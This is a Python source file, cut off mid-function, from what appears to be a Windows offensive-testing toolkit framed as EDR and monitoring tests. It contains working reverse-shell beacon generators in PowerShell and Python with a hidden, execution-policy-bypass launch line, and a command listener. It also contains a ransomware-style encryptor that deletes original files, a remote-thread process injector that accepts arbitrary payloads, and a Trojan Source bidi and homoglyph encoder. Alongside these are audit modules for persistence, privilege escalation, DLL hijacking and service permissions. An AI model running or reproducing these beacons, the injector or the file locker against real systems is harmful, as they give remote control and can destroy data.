"""PC tab — Windows endpoint offensive testing.

Every module here is a *test* module: it either exercises a behaviour on this
box so a monitor can be measured against it, or it audits a configuration and
reports what an attacker would find. Nothing is installed, nothing is hidden.
"""

import base64
import csv
import ctypes
import io
import os
import random
import re
import socket
import struct
import subprocess
import sys
import threading
import time

import szn
from szn import (BOLD, CYAN, DIM, GREEN, GREY, PURPLE, RED, YELLOW, _parser,
                 human, log, register, style)
from modules.common import (CREDS, WINDOWS, ensure_state, is_user_writable,
                            parallel, powershell, print_table, rand_token, read_json,
                            run, write_json, writable_dir, lines_from, read_bytes, read_text)

try:
    import winreg
except ImportError:  # non-Windows: every module reports and exits
    winreg = None

K32 = ctypes.WinDLL("kernel32", use_last_error=True) if WINDOWS else None
ADV = ctypes.WinDLL("advapi32", use_last_error=True) if WINDOWS else None
PSAPI = ctypes.WinDLL("psapi", use_last_error=True) if WINDOWS else None
USER32 = ctypes.WinDLL("user32", use_last_error=True) if WINDOWS else None

DANGEROUS_PRIVS = {
    "SeDebugPrivilege", "SeImpersonatePrivilege", "SeAssignPrimaryTokenPrivilege",
    "SeBackupPrivilege", "SeRestorePrivilege", "SeTakeOwnershipPrivilege",
    "SeLoadDriverPrivilege", "SeCreateTokenPrivilege", "SeTcbPrivilege",
    "SeSecurityPrivilege", "SeRelabelPrivilege",
}


def _need_windows(name: str) -> bool:
    if WINDOWS:
        return False
    log("err", f"{name} is Windows-only — this host is {sys.platform}")
    return True


def _report(title: str, rows: list[tuple], headers: tuple[str, ...]) -> None:
    print(style(f"  {title}", BOLD, PURPLE))
    if not rows:
        print(style("  nothing found", DIM, GREY))
        return
    print()
    print_table(rows, headers, gap="   ")
    print()
    print(style(f"  {len(rows)} row(s)", DIM, GREY))


# ============================================================== rat =========

PS_BEACON = r"""# SZN RAT test beacon — reverse shell over TCP.
# Behavioural signature: outbound connect, child cmd.exe, no service host.
$ErrorActionPreference='SilentlyContinue'
$c=New-Object Net.Sockets.TCPClient('{host}',{port})
$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}}
while(($i=$s.Read($b,0,$b.Length)) -ne 0){{
  $d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i)
  $o=(iex $d 2>&1|Out-String)
  $p=$o+'PS '+(pwd).Path+'> '
  $sb=([text.encoding]::ASCII).GetBytes($p)
  $s.Write($sb,0,$sb.Length);$s.Flush()
}}
$c.Close()
"""

PY_BEACON = '''# SZN RAT test beacon — {host}:{port}
import socket, subprocess, os
s = socket.create_connection(("{host}", {port}))
os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
subprocess.call(["cmd.exe" if os.name == "nt" else "/bin/sh"])
'''


@register("rat", "pc", "remote-access behaviour: beacon + listener",
          "szn rat gen -o b.ps1 --host 127.0.0.1 -p 4444 | szn rat listen -p 4444")
def cmd_rat(argv):
    p = _parser("rat", "Generate a test beacon, or run the listener that receives it.")
    sub = p.add_subparsers(dest="mode", required=True)
    g = sub.add_parser("gen")
    g.add_argument("-o", "--out", default="beacon.ps1")
    g.add_argument("--host", required=True)
    g.add_argument("-p", "--port", type=int, default=4444)
    g.add_argument("--lang", choices=("ps", "py"), default="ps")
    l = sub.add_parser("listen")
    l.add_argument("-p", "--port", type=int, default=4444)
    l.add_argument("--exec", dest="once", help="run one command and exit")
    l.add_argument("--bind", default="0.0.0.0")
    a = p.parse_args(argv)

    if a.mode == "gen":
        template = PS_BEACON if a.lang == "ps" else PY_BEACON
        payload = template.format(host=a.host, port=a.port)
        with open(a.out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(payload)
        print(style(f"  beacon   {os.path.abspath(a.out)}", GREEN))
        print(style(f"  calls    {a.host}:{a.port}", DIM, GREY))
        if a.lang == "ps":
            print(style("  run      powershell -w hidden -ep bypass -f " + a.out, DIM, GREY))
        else:
            print(style("  run      python " + a.out, DIM, GREY))
        return 0

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((a.bind, a.port))
    server.listen(1)
    print(style(f"  listening on {a.bind}:{a.port}", CYAN))
    conn, addr = server.accept()
    print(style(f"  session  {addr[0]}:{addr[1]}", GREEN))
    conn.settimeout(0.5)
    if a.once:
        conn.sendall((a.once + "\r\n").encode())
        time.sleep(0.6)
        try:
            print(conn.recv(65535).decode("utf-8", "replace"))
        except socket.timeout:
            print(style("  no output", YELLOW))
        conn.close()
        server.close()
        return 0
    try:
        while True:
            cmd = input(style("shell> ", PURPLE))
            if cmd.strip() in ("exit", "quit"):
                break
            conn.sendall((cmd + "\r\n").encode())
            time.sleep(0.35)
            buf = b""
            try:
                while True:
                    chunk = conn.recv(65535)
                    if not chunk:
                        break
                    buf += chunk
                    if len(chunk) < 65535:
                        break
            except socket.timeout:
                pass
            sys.stdout.write(buf.decode("utf-8", "replace"))
            sys.stdout.flush()
    except (KeyboardInterrupt, EOFError):
        pass
    finally:
        conn.close()
        server.close()
    return 0


# =========================================================== trojan =========

BIDI = {"LRO": "\u202d", "RLO": "\u202e", "LRI": "\u2066", "RLI": "\u2067",
        "PDI": "\u2069", "LRE": "\u202a", "RLE": "\u202b", "PDF": "\u202c"}
BIDI_CHARS = set(BIDI.values())
LOOKALIKE = str.maketrans({"a": "\u0430", "e": "\u0435", "o": "\u043e", "p": "\u0440",
                           "c": "\u0441", "x": "\u0445", "y": "\u0443", "i": "\u0456",
                           "s": "\u0455", "j": "\u0458", "A": "\u0410", "B": "\u0412",
                           "C": "\u0421", "E": "\u0415", "H": "\u041d", "K": "\u041a",
                           "M": "\u041c", "O": "\u041e", "P": "\u0420", "T": "\u0422",
                           "X": "\u0425"})


@register("trojan", "pc", "unicode bidi trojan-source encode / scan",
          "szn trojan encode <text> [--lookalike] | szn trojan scan <file>")
def cmd_trojan(argv):
    p = _parser("trojan", "Trojan Source (CVE-2021-42574): hide logic behind bidi overrides.")
    sub = p.add_subparsers(dest="mode", required=True)
    e = sub.add_parser("encode")
    e.add_argument("text")
    e.add_argument("--lookalike", action="store_true", help="also swap ASCII for Cyrillic twins")
    s = sub.add_parser("scan")
    s.add_argument("path")
    a = p.parse_args(argv)

    if a.mode == "encode":
        text = a.text
        if a.lookalike:
            text = text.translate(LOOKALIKE)
        encoded = BIDI["RLO"] + text[::-1] + BIDI["PDF"]
        print(style("  encoded:", PURPLE))
        print("  " + encoded)
        print()
        print(style("  as rendered:", DIM, GREY))
        print("  " + text)
        print()
        print(style(f"  {len(encoded)} chars, {sum(1 for c in encoded if c in BIDI_CHARS)}"
                    " bidi control(s)", DIM, GREY))
        return 0

    if not os.path.isfile(a.path):
        log("err", f"no such file: {a.path}")
        return 1
    text = read_text(a.path)
    hits = []
    for lineno, line in enumerate(text.splitlines(), 1):
        for col, ch in enumerate(line, 1):
            if ch in BIDI_CHARS:
                name = next((k for k, v in BIDI.items() if v == ch), "?")
                hits.append((lineno, col, name, hex(ord(ch))))
    if not hits:
        print(style("  clean: no bidi control characters", GREEN))
        return 0
    print_table(hits, ("line", "col", "control", "codepoint"))
    print()
    print(style(f"  {len(hits)} control character(s) — this file renders differently "
                "than it parses", RED))
    return 1


# =========================================================== ransim =========

def _keystream(key: bytes, nonce: bytes, length: int) -> bytes:
    """SHA-256 counter-mode keystream. Stdlib has no AES; this is a real PRF stream."""
    import hashlib
    out = bytearray()
    counter = 0
    while len(out) < length:
        out += hashlib.sha256(key + nonce + struct.pack(">Q", counter)).digest()
        counter += 1
    return bytes(out[:length])


def _walk_files(root: str) -> list[str]:
    found = []
    for base, _dirs, files in os.walk(root):
        for name in files:
            found.append(os.path.join(base, name))
    return found


@register("ransim", "pc", "ransomware simulator: encrypt / decrypt a canary tree",
          "szn ransim encrypt <dir> | szn ransim decrypt <dir> -k key.bin")
def cmd_ransim(argv):
    p = _parser("ransim", "Reversible file-locking simulator with a real key and a recovery note.")
    sub = p.add_subparsers(dest="mode", required=True)
    e = sub.add_parser("encrypt")
    e.add_argument("root")
    e.add_argument("-k", "--key", help="write the key here")
    e.add_argument("--note", default="RECOVERY.txt")
    d = sub.add_parser("decrypt")
    d.add_argument("root")
    d.add_argument("-k", "--key", required=True)
    a = p.parse_args(argv)

    if a.mode == "encrypt":
        if not os.path.isdir(a.root):
            log("err", f"not a directory: {a.root}")
            return 1
        key = os.urandom(32)
        key_path = a.key or os.path.join(a.root, "..", "szn-ransim.key")
        key_path = os.path.abspath(key_path)
        with open(key_path, "wb") as fh:
            fh.write(key)
        targets = [f for f in _walk_files(a.root)
                   if not f.endswith(".sznlocked") and os.path.abspath(f) != key_path]
        locked = 0
        before = 0
        for path in targets:
            try:
                raw = open(path, "rb").read()
            except Exception:
                continue
            before += len(raw)
            nonce = os.urandom(16)
            stream = _keystream(key, nonce, len(raw))
            blob = b"SZNL1" + nonce + bytes(x ^ y for x, y in zip(raw, stream))
            with open(path + ".sznlocked", "wb") as fh:
                fh.write(blob)
            os.remove(path)
            locked += 1
        note = os.path.join(a.root, a.note)
        with open(note, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("SZN RANSOMWARE SIMULATOR\n\n"
                     f"{locked} file(s) locked, {before} bytes processed.\n"
                     "This is a test artifact. The key is at:\n"
                     f"  {key_path}\n\n"
                     "Restore with:\n"
                     f"  szn ransim decrypt {a.root} -k {key_path}\n")
        print(style(f"  locked   {locked} file(s)", RED))
        print(style(f"  key      {key_path}", PURPLE))
        print(style(f"  note     {note}", DIM, GREY))
        return 0

    if not os.path.isfile(a.key):
        log("err", f"no key file: {a.key}")
        return 1
    key = read_bytes(a.key)
    restored = 0
    for path in _walk_files(a.root):
        if not path.endswith(".sznlocked"):
            continue
        blob = open(path, "rb").read()
        if not blob.startswith(b"SZNL1") or len(blob) < 21:
            continue
        nonce, body = blob[5:21], blob[21:]
        stream = _keystream(key, nonce, len(body))
        raw = bytes(x ^ y for x, y in zip(body, stream))
        original = path[:-len(".sznlocked")]
        with open(original, "wb") as fh:
            fh.write(raw)
        os.remove(path)
        restored += 1
    print(style(f"  restored {restored} file(s)", GREEN))
    return 0


# ========================================================== persist =========

def _run_key_values() -> list[tuple[str, str, str]]:
    out = []
    roots = [
        ("HKCU", winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run"),
        ("HKCU", winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\RunOnce"),
        ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"),
        ("HKLM", winreg.HKEY_LOCAL_MACHINE,
         r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"),
    ]
    for hive_name, hive, sub in roots:
        try:
            with winreg.OpenKey(hive, sub) as key:
                count = winreg.QueryInfoKey(key)[1]
                for i in range(count):
                    name, value, _ = winreg.EnumValue(key, i)
                    out.append((f"{hive_name}\\...\\Run", name, str(value)))
        except OSError:
            continue
    return out


def _startup_dirs() -> list[tuple[str, str]]:
    dirs = []
    for label, path in (
        ("user", os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup")),
        ("common", os.path.join(os.environ.get("ProgramData", ""), r"Microsoft\Windows\Start Menu\Programs\Startup")),
    ):
        if path and os.path.isdir(path):
            for name in os.listdir(path):
                dirs.append((label, os.path.join(path, name)))
    return dirs


def _scheduled_tasks() -> list[tuple[str, str, str]]:
    code, out = run(["schtasks", "/query", "/fo", "csv", "/v", "/nh"], timeout=30)
    rows = []
    if code != 0:
        return rows
    for row in csv.reader(io.StringIO(out)):
        if len(row) < 9:
            continue
        name, logon, action = row[1], row[4], row[8]
        rows.append((name, action, logon))
    return rows


def _auto_services() -> list[tuple[str, str, str]]:
    code, out = run(["sc", "query", "state=", "all"], timeout=30)
    names = re.findall(r"SERVICE_NAME:\s*(\S+)", out or "")
    rows = []
    for name in names:
        c, text = run(["sc", "qc", name], timeout=10)
        start = re.search(r"START_TYPE\s*:\s*\d+\s+(\w+)", text)
        path = re.search(r"BINARY_PATH_NAME\s*:\s*(.+)", text)
        if start and path and start.group(1).upper() in ("AUTO_START", "AUTO"):
            rows.append((name, path.group(1).strip(), start.group(1)))
    return rows


def _target_path(command: str) -> str:
    """The executable an autostart entry launches.

    Unquoted paths with spaces are the classic ambiguity: take the longest
    leading substring that is an existing file, which is what the loader
    actually resolves.
    """
    command = command.strip()
    if not command:
        return ""
    if command.startswith('"'):
        end = command.find('"', 1)
        return command[1:end] if end > 0 else command
    parts = command.split()
    for i in range(len(parts), 0, -1):
        candidate = " ".join(parts[:i])
        if os.path.isfile(candidate):
            return candidate
    return parts[0]


@register("persist", "pc", "audit startup: Run keys, Startup, tasks, services, WMI",
          "szn persist [--all]")
def cmd_persist(argv):
    p = _parser("persist", "Enumerate every autostart surface and flag writable targets.")
    p.add_argument("--all", action="store_true", help="include services and WMI")
    a = p.parse_args(argv)
    if _need_windows("persist"):
        return 1

    rows = []
    for hive, name, value in _run_key_values():
        target = _target_path(value)
        if hive.startswith("HKCU"):
            flag = "user-scope"
        else:
            flag = "writable" if is_user_writable(target) else "ok"
        rows.append((hive, name, value[:64], flag))
    for where, path in _startup_dirs():
        flag = "user-scope" if where == "user" else (
            "writable" if is_user_writable(path) else "ok")
        rows.append(("startup/" + where, os.path.basename(path), path[:64], flag))

    seen: set[tuple[str, str]] = set()
    for name, action, logon in _scheduled_tasks():
        if name.startswith(("\\Microsoft\\Windows\\", "\\SoftLanding\\")):
            continue
        target = _target_path(action)
        if not target or target.lower().startswith(("c:\\windows\\system32", "%windir%")):
            continue
        if (name, target) in seen:
            continue
        seen.add((name, target))
        flag = "writable" if is_user_writable(target) else "ok"
        rows.append(("task", name, f"{target[:44]} [{logon}]", flag))

    if a.all:
        for name, path, start in _auto_services():
            target = _target_path(path)
            flag = "writable" if is_user_writable(target) else "ok"
            rows.append(("service", name, path[:64], flag))
        code, out = powershell(
            "Get-CimInstance -Namespace root/subscription -Class __EventFilter "
            "| Select-Object -ExpandProperty Query")
        if code == 0 and out.strip():
            for line in out.strip().splitlines()[:10]:
                rows.append(("wmi-filter", "subscription", line.strip()[:64], "review"))

    _report("autostart surfaces", rows, ("surface", "name", "target", "state"))
    risky = [r for r in rows if r[3] in ("writable", "review")]
    if risky:
        print(style(f"  {len(risky)} surface(s) point at a user-writable path — "
                    "those run as whoever the entry specifies", YELLOW))
    return 0


# ========================================================== privesc =========

def _unquoted_services() -> list[tuple[str, str, str]]:
    found = []
    for name, path, _start in _auto_services():
        raw = path.strip()
        if raw.startswith('"') or " " not in raw:
            continue
        exe = raw.split(" ")[0]
        if not exe.lower().endswith(".exe"):
            continue
        parent = os.path.dirname(exe)
        if writable_dir(parent):
            found.append((name, exe, parent))
    return found


def _registry_value(hive, sub, name):
    try:
        with winreg.OpenKey(hive, sub) as key:
            return winreg.QueryValueEx(key, name)[0]
    except OSError:
        return None


@register("privesc", "pc", "audit local privilege-escalation surfaces",
          "szn privesc")
def cmd_privesc(argv):
    _parser("privesc", "Check the classic local escalation surfaces on this host.").parse_args(argv)
    if _need_windows("privesc"):
        return 1

    findings = []

    for name, exe, parent in _unquoted_services():
        findings.append(("high", "unquoted service path", f"{name}: {exe}"))

    for hive, label in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        val = _registry_value(hive, r"SOFTWARE\Policies\Microsoft\Windows\Installer",
                              "AlwaysInstallElevated")
        if val == 1:
            findings.append(("high", "AlwaysInstallElevated", f"{label} policy is 1"))

    pwd = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                          r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
                          "DefaultPassword")
    if pwd:
        findings.append(("high", "plaintext autologon password", "Winlogon\\DefaultPassword set"))

    for entry in os.environ.get("PATH", "").split(os.pathsep):
        entry = entry.strip()
        if entry and writable_dir(entry):
            findings.append(("medium", "writable PATH entry", entry))

    for name, path, _start in _auto_services():
        target = _target_path(path)
        if target and os.path.isfile(target) and is_user_writable(target):
            findings.append(("high", "service binary is user-writable", f"{name}: {target}"))

    code, out = run(["whoami", "/priv"], timeout=15)
    if code == 0:
        for line in out.splitlines():
            for priv in DANGEROUS_PRIVS:
                if priv in line and "Enabled" in line:
                    findings.append(("medium", "token holds a dangerous privilege", priv))

    rows = [(sev.upper(), what, detail[:70]) for sev, what, detail in findings]
    _report("escalation surfaces", rows, ("severity", "surface", "detail"))
    if not findings:
        print(style("  no classic local escalation surface found", GREEN))
    return 0


# =========================================================== inject =========

STUB_EXIT = bytes.fromhex("31c0c3")                       # xor eax,eax ; ret
STUB_SPIN = bytes.fromhex("b9ffffff0fffffc975fbc3")       # mov ecx,0x0fffffff ; dec ecx ; jnz -5 ; ret


@register("inject", "pc", "process injection simulator (CreateRemoteThread)",
          "szn inject [--pid N | --spawn notepad.exe] [--stub spin] [--dry-run]")
def cmd_inject(argv):
    p = _parser("inject", "Remote thread injection into a benign process, to test EDR coverage.")
    p.add_argument("--pid", type=int, help="target pid (default: spawn the target)")
    p.add_argument("--spawn", default="notepad.exe")
    p.add_argument("--stub", choices=("exit", "spin"), default="spin")
    p.add_argument("--payload", help="raw bytes to inject instead of the stub")
    p.add_argument("--dry-run", action="store_true")
    a = p.parse_args(argv)
    if _need_windows("inject"):
        return 1

    stub = STUB_EXIT if a.stub == "exit" else STUB_SPIN
    if a.payload:
        stub = read_bytes(a.payload)
        if not stub:
            log("err", f"payload is empty or missing: {a.payload}")
            return 1
    print(style(f"  payload  {len(stub)} bytes ({a.stub})", DIM, GREY))

    if a.dry_run:
        print(style("  dry-run: OpenProcess / VirtualAllocEx / WriteProcessMemory / "
                    "CreateRemoteThread not called", YELLOW))
        return 0

    proc = None
    pid = a.pid
    if not pid:
        proc = subprocess.Popen([a.spawn], stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL)
        pid = proc.pid
        time.sleep(0.6)
    print(style(f"  target   pid {pid}", PURPLE))

    PROCESS_ALL = 0x1F0FFF
    MEM_COMMIT_RESERVE = 0x3000
    PAGE_RWX = 0x40
    K32.OpenProcess.restype = ctypes.c_void_p
    K32.OpenProcess.argtypes = [ctypes.c_uint32, ctypes.c_int, ctypes.c_uint32]
    K32.VirtualAllocEx.restype = ctypes.c_void_p
    K32.VirtualAllocEx.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t,
                                   ctypes.c_uint32, ctypes.c_uint32]
    K32.WriteProcessMemory.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
                                       ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)]
    K32.CreateRemoteThread.restype = ctypes.c_void_p
    K32.CreateRemoteThread.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t,
                                       ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32,
                                       ctypes.POINTER(ctypes.c_uint32)]

    handle = K32.OpenProcess(PROCESS_ALL, False, pid)
    if not handle:
        log("err", f"OpenProcess failed: {ctypes.get_last_error()}")
        if proc:
            proc.kill()
        return 1
    print(style("  handle   acquired (PROCESS_ALL_ACCESS)", GREEN))

    remote = K32.VirtualAllocEx(handle, None, len(stub), MEM_COMMIT_RESERVE, PAGE_RWX)
    if not remote:
        log("err", f"VirtualAllocEx failed: {ctypes.get_last_error()}")
        K32.CloseHandle(handle)
        if proc:
            proc.kill()
        return 1
    print(style(f"  memory   0x{remote:x} (RWX)", GREEN))

    written = ctypes.c_size_t(0)
    ok = K32.WriteProcessMemory(handle, remote, stub, len(stub), ctypes.byref(written))
    if not ok:
        log("err", f"WriteProcessMemory failed: {ctypes.get_last_error()}")
        K32.CloseHandle(handle)
        if proc:
            proc.kill()
        return 1
    print(style(f"  wrote    {written.value} bytes", GREEN))

    tid = ctypes.c_uint32(0)
    thread = K32.CreateRemoteThread(handle, None, 0, remote, None, 0, ctypes.byref(tid))
    if not thread:
        log("err", f"CreateRemoteThread failed: {ctypes.get_last_error()}")
        K32.CloseHandle(handle)
        if proc:
            proc.kill()
        return 1
    print(style(f"  thread   tid {tid.value} in pid {pid}", RED))
    print()
    print(style("  telemetry this should have produced: process access 0x1F0FFF, "
                "remote RWX alloc, remote thread create", DIM, GREY))

    K32.WaitForSingleObject(thread, 1500)
    K32.CloseHandle(thread)
    K32.CloseHandle(handle)
    if proc:
        try:
            proc.wait(timeout=2)
        except Exception:
            proc.kill()
    return 0


# ============================================================= dll ==========

WRITABLE_MARKERS = ("\\appdata\\", "\\temp\\", "\\users\\public\\", "\\downloads\\",
                    "\\desktop\\", "\\documents\\", "\\programdata\\")


@register("dllaudit", "pc", "find DLL search-path hijack exposure",
          "szn dllaudit [--pid N] [--limit 40]")
def cmd_dllaudit(argv):
    p = _parser("dllaudit", "List modules loaded from user-writable paths, and writable PATH dirs.")
    p.add_argument("--pid", type=int, help="one process instead of every process")
    p.add_argument("--limit", "--max", dest="limit", type=int, default=0, help="0 = every process")
    a = p.parse_args(argv)
    if _need_windows("dllaudit"):
        return 1

    PSAPI.EnumProcesses.argtypes = [ctypes.POINTER(ctypes.c_uint32), ctypes.c_uint32,
                                    ctypes.POINTER(ctypes.c_uint32)]
    K32.OpenProcess.restype = ctypes.c_void_p
    K32.OpenProcess.argtypes = [ctypes.c_uint32, ctypes.c_int, ctypes.c_uint32]
    PSAPI.EnumProcessModulesEx.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p),
                                           ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32),
                                           ctypes.c_uint32]
    PSAPI.GetModuleFileNameExW.argtypes = [ctypes.c_void_p, ctypes.c_void_p,
                                           ctypes.c_wchar_p, ctypes.c_uint32]

    pids = (ctypes.c_uint32 * 2048)()
    needed = ctypes.c_uint32(0)
    PSAPI.EnumProcesses(pids, ctypes.sizeof(pids), ctypes.byref(needed))
    count = needed.value // ctypes.sizeof(ctypes.c_uint32)
    candidates = [a.pid] if a.pid else [p for p in pids[:count] if p]

    rows = []
    scanned = 0
    attempted = 0
    dir_cache: dict[str, bool] = {}

    def dir_writable(folder: str) -> bool:
        if folder not in dir_cache:
            dir_cache[folder] = writable_dir(folder)
        return dir_cache[folder]

    for pid in candidates:
        if a.limit and scanned >= a.limit:
            break
        attempted += 1
        handle = K32.OpenProcess(0x0410, False, pid)  # QUERY_INFO | VM_READ
        if not handle:
            continue
        mods = (ctypes.c_void_p * 512)()
        got = ctypes.c_uint32(0)
        if not PSAPI.EnumProcessModulesEx(handle, mods, ctypes.sizeof(mods),
                                          ctypes.byref(got), 0x03):
            K32.CloseHandle(handle)
            continue
        scanned += 1
        buf = ctypes.create_unicode_buffer(1024)
        for i in range(min(512, got.value // ctypes.sizeof(ctypes.c_void_p))):
            if PSAPI.GetModuleFileNameExW(handle, mods[i], buf, 1024):
                path = buf.value
                if dir_writable(os.path.dirname(path)):
                    rows.append((pid, os.path.basename(path), path))
        K32.CloseHandle(handle)

    print(style(f"  scanned  {scanned} of {attempted} process(es) opened", DIM, GREY))
    _report("modules loaded from user-writable paths", rows, ("pid", "module", "path"))

    path_rows = []
    for entry in os.environ.get("PATH", "").split(os.pathsep):
        entry = entry.strip()
        if entry and writable_dir(entry):
            path_rows.append(("PATH", entry))
    cwd = os.getcwd()
    if writable_dir(cwd):
        path_rows.append(("cwd", cwd))
    safe = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                           r"SYSTEM\CurrentControlSet\Control\Session Manager",
                           "SafeDllSearchMode") if winreg else None
    print(style(f"  SafeDllSearchMode: {safe if safe is not None else 'unset (default 1)'}",
                DIM, GREY))
    _report("writable search-path entries", path_rows, ("kind", "directory"))
    return 0


# ========================================================= service =========

def _sddl_weak(sddl: str) -> list[str]:
    weak = []
    for ace in re.findall(r"\(([^)]*)\)", sddl or ""):
        parts = ace.split(";")
        if len(parts) < 6:
            continue
        rights, trustee = parts[2], parts[5]
        broad = trustee in ("WD", "RU", "BU", "AU", "CO", "AN", "LG", "S-1-1-0",
                            "S-1-5-32-545", "S-1-5-11")
        if broad and (rights.startswith("FA") or "WP" in rights or "CC" in rights
                      or "0x" in rights):
            weak.append(f"{trustee}:{rights}")
    return weak


@register("service", "pc", "audit service permissions and binary paths",
          "szn service [--name N]")
def cmd_service(argv):
    p = _parser("service", "Check every service for weak DACLs, unquoted paths, writable binaries.")
    p.add_argument("--name", help="one service")
    a = p.parse_args(argv)
    if _need_windows("service"):
        return 1

    names = [a.name] if a.name else re.findall(
        r"SERVICE_NAME:\s*(\S+)", run(["sc", "query", "state=", "all"], timeout=30)[1] or "")
    rows = []
    for name in names:
        _c, qc = run(["sc", "qc", name], timeout=10)
        _c2, sd = run(["sc", "sdshow", name], timeout=10)
        path = re.search(r"BINARY_PATH_NAME\s*:\s*(.+)", qc)
        start = re.search(r"START_TYPE\s*:\s*\d+\s+(\w+)", qc)
        if not path:
            continue
        raw = path.group(1).strip()
        issues = []
        if not raw.startswith('"') and " " in raw and raw.lower().endswith(".exe") is False:
            issues.append("unquoted")
        target = _target_path(raw)
        if target and os.path.isfile(target) and is_user_writable(target):
            issues.append("writable-binary")
        weak = _sddl_weak(sd)
        if weak:
            issues.append("weak-dacl")
        if issues:
            rows.append((name, start.group(1) if start else "?", raw[:52], ",".join(issues)))
    _report("service findings", rows, ("service", "start", "binary", "issues"))
    return 0


# =========================================================== token =========

TOKEN_QUERY = 0x0008
TokenUser, TokenGroups, TokenPrivileges, TokenElevation, TokenIntegrityLevel = 1, 2, 3, 20, 25


def _sid_string(sid_ptr) -> str:
    ADV.ConvertSidToStringSidW.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_wchar_p)]
    out = ctypes.c_wchar_p()
    if ADV.ConvertSidToStringSidW(sid_ptr, ctypes.byref(out)):
        return out.value
    return "?"


def _sid_name(sid_ptr) -> str:
    ADV.LookupAccountSidW.argtypes = [ctypes.c_wchar_p, ctypes.c_void_p, ctypes.c_wchar_p,
                                      ctypes.POINTER(ctypes.c_uint32), ctypes.c_wchar_p,
                                      ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(ctypes.c_uint32)]
    name = ctypes.create_unicode_buffer(256)
    domain = ctypes.create_unicode_buffer(256)
    nlen = ctypes.c_uint32(256)
    dlen = ctypes.c_uint32(256)
    use = ctypes.c_uint32(0)
    if ADV.LookupAccountSidW(None, sid_ptr, name, ctypes.byref(nlen), domain,
                             ctypes.byref(dlen), ctypes.byref(use)):
        return f"{domain.value}\\{name.value}" if domain.value else name.value
    return _sid_string(sid_ptr)


@register("tokaudit", "pc", "examine token privileges, groups, integrity",
          "szn tokaudit")
def cmd_token(argv):
    _parser("tokaudit", "Dump the current token: privileges, groups, integrity, elevation.").parse_args(argv)
    if _need_windows("tokaudit"):
        return 1

    handle = ctypes.c_void_p()
    K32.GetCurrentProcess.restype = ctypes.c_void_p
    ADV.OpenProcessToken.argtypes = [ctypes.c_void_p, ctypes.c_uint32,
                                     ctypes.POINTER(ctypes.c_void_p)]
    ADV.OpenProcessToken.restype = ctypes.c_int
    if not ADV.OpenProcessToken(K32.GetCurrentProcess(), TOKEN_QUERY, ctypes.byref(handle)):
        log("err", f"OpenProcessToken failed: {ctypes.get_last_error()}")
        return 1
    size = ctypes.c_uint32(0)
    ADV.GetTokenInformation(handle, TokenElevation, None, 0, ctypes.byref(size))
    buf = ctypes.create_string_buffer(size.value)
    ADV.GetTokenInformation(handle, TokenElevation, buf, size.value, ctypes.byref(size))
    elevated = ctypes.cast(buf, ctypes.POINTER(ctypes.c_uint32)).contents.value

    ADV.GetTokenInformation(handle, TokenIntegrityLevel, None, 0, ctypes.byref(size))
    buf = ctypes.create_string_buffer(size.value)
    ADV.GetTokenInformation(handle, TokenIntegrityLevel, buf, size.value, ctypes.byref(size))
    sid_ptr = ctypes.cast(buf, ctypes.POINTER(ctypes.c_void_p)).contents.value
    ADV.GetSidSubAuthorityCount.argtypes = [ctypes.c_void_p]
    ADV.GetSidSubAuthorityCount.restype = ctypes.POINTER(ctypes.c_ubyte)
    ADV.GetSidSubAuthority.argtypes = [ctypes.c_void_p, ctypes.c_uint32]
    ADV.GetSidSubAuthority.restype = ctypes.POINTER(ctypes.c_uint32)
    rid = ADV.GetSidSubAuthority(sid_ptr, ADV.GetSidSubAuthorityCount(sid_ptr).contents.value - 1).contents.value
    integrity = {0x0000: "untrusted", 0x1000: "low", 0x2000: "medium",
                 0x2100: "medium-plus", 0x3000: "high", 0x4000: "system"}.get(rid, hex(rid))

    print(style(f"  integrity  {integrity}", PURPLE))
    print(style(f"  elevated   {'yes' if elevated else 'no'}", PURPLE))

    ADV.GetTokenInformation(handle, TokenPrivileges, None, 0, ctypes.byref(size))
    buf = ctypes.create_string_buffer(size.value)
    ADV.GetTokenInformation(handle, TokenPrivileges, buf, size.value, ctypes.byref(size))
    count = ctypes.cast(buf, ctypes.POINTER(ctypes.c_uint32)).contents.value
    base = ctypes.addressof(buf) + 4
    rows = []
    for i in range(count):
        luid = ctypes.cast(base + i * 12, ctypes.POINTER(ctypes.c_uint64)).contents.value
        attrs = ctypes.cast(base + i * 12 + 8, ctypes.POINTER(ctypes.c_uint32)).contents.value
        name = ctypes.create_unicode_buffer(256)
        nlen = ctypes.c_uint32(256)
        ADV.LookupPrivilegeNameW(None, ctypes.byref(ctypes.c_uint64(luid)), name, ctypes.byref(nlen))
        label = name.value or f"LUID-{luid}"
        enabled = "enabled" if attrs & 0x2 else "disabled"
        risky = "yes" if label in DANGEROUS_PRIVS else ""
